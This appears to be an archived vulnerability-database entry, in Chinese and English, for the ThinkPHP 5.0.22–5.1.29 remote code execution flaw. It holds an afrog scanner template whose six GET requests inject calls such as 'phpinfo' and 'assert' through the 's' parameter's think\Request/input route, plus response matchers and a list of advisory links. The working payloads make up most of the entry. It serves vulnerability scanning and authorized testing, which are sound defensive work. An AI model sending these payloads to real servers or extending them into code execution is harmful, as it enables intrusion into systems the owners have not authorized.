---
title: 'thinkphp-5024-5130-rce: ThinkPHP 5.0.22 TO 5.1.29 RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ThinkPHP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-5024-5130-rce.yaml
biupoc_url: https://poc.biu.life/ti/wIPxzipaDNZD2GmD_MdoTBkS6J10Ojy2ngv2-CyOr0liCVqKNHU-KC0EPBCZeUzWLzMdyvffVl5LvArHwowsH3Jx3PhnTjdIOz8
references:
- https://www.acunetix.com/vulnerabilities/web/thinkphp-v5-0-22-5-1-29-remote-code-execution-vulnerability/
- https://www.exploit-db.com/exploits/46150
- https://beaglesecurity.com/blog/vulnerability/thinkphp-thinkphp-5-0-22rce.html
- https://www.tenable.com/plugins/was/112565
- https://fortiguard.fortinet.com/outbreak-alert/html/thinkphp-rce
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.md
- https://nsfocusglobal.com/thinkphp-remote-code-execution-vulnerability-handling-guide/
- https://www.f5.com/labs/articles/threat-actors-rapidly-adopt-new-thinkphp-rce-exploit-to-spread-i
- https://www.exploit-db.com/exploits/45978
- https://threatprotect.qualys.com/2019/03/15/thinkphp-remote-code-execution-vulnerability/
- https://www.akamai.com/blog/security-research/2024-thinkphp-applications-exploit-1-days-dama-webshell
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5-rce/README.md
- https://blog.thinkphp.cn/869075
- https://blog.thinkphp.cn/910675
---

# thinkphp-5024-5130-rce: ThinkPHP 5.0.22 TO 5.1.29 RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wIPxzipaDNZD2GmD_MdoTBkS6J10Ojy2ngv2-CyOr0liCVqKNHU-KC0EPBCZeUzWLzMdyvffVl5LvArHwowsH3Jx3PhnTjdIOz8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkPHP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability in ThinkPHP allows remote unauthenticated attackers to cause the product to execute arbitrary code via the 's' parameter.

## PoC

```yaml
id: thinkphp-5024-5130-rce

info:
  name: ThinkPHP 5.0.22 TO 5.1.29  RCE
  author: lark-lab
  severity: critical
  description: A vulnerability in ThinkPHP allows remote unauthenticated attackers to cause the product to execute arbitrary code via the 's' parameter.

rules:
  r0:
    request:
      method: GET
      path: "/?s=index/\\think\\Request/input&filter[]=phpinfo&data=-1"
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
  r1:
    request:
      method: GET
      path: "/?s=index/\\think\\request/input?data[]=phpinfo()&filter=assert"
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
  r00:
    request:
      method: GET
      path: "/?s=admin/\\think\\Request/input&filter[]=phpinfo&data=-1"
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
  r11:
    request:
      method: GET
      path: "/?s=admin/\\think\\request/input?data[]=phpinfo()&filter=assert"
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
  r000:
    request:
      method: GET
      path: "/?s=api/\\think\\Request/input&filter[]=phpinfo&data=-1"
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
  r111:
    request:
      method: GET
      path: "/?s=api/\\think\\request/input?data[]=phpinfo()&filter=assert"
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
expression: r0() || r1() || r00() || r11() || r000() || r111()
```

独立文件：[`pocs/2025/2025_thinkphp-5024-5130-rce-thinkphp-5-0-22-to-5-1-29-rce.yaml`](../../pocs/2025/2025_thinkphp-5024-5130-rce-thinkphp-5-0-22-to-5-1-29-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-5024-5130-rce.yaml
- https://www.acunetix.com/vulnerabilities/web/thinkphp-v5-0-22-5-1-29-remote-code-execution-vulnerability/
- https://www.exploit-db.com/exploits/46150
- https://beaglesecurity.com/blog/vulnerability/thinkphp-thinkphp-5-0-22rce.html
- https://www.tenable.com/plugins/was/112565
- https://fortiguard.fortinet.com/outbreak-alert/html/thinkphp-rce
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.md
- https://nsfocusglobal.com/thinkphp-remote-code-execution-vulnerability-handling-guide/
- https://www.f5.com/labs/articles/threat-actors-rapidly-adopt-new-thinkphp-rce-exploit-to-spread-i
- https://www.exploit-db.com/exploits/45978
- https://threatprotect.qualys.com/2019/03/15/thinkphp-remote-code-execution-vulnerability/
- https://www.akamai.com/blog/security-research/2024-thinkphp-applications-exploit-1-days-dama-webshell
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5-rce/README.md
- https://blog.thinkphp.cn/869075
- https://blog.thinkphp.cn/910675
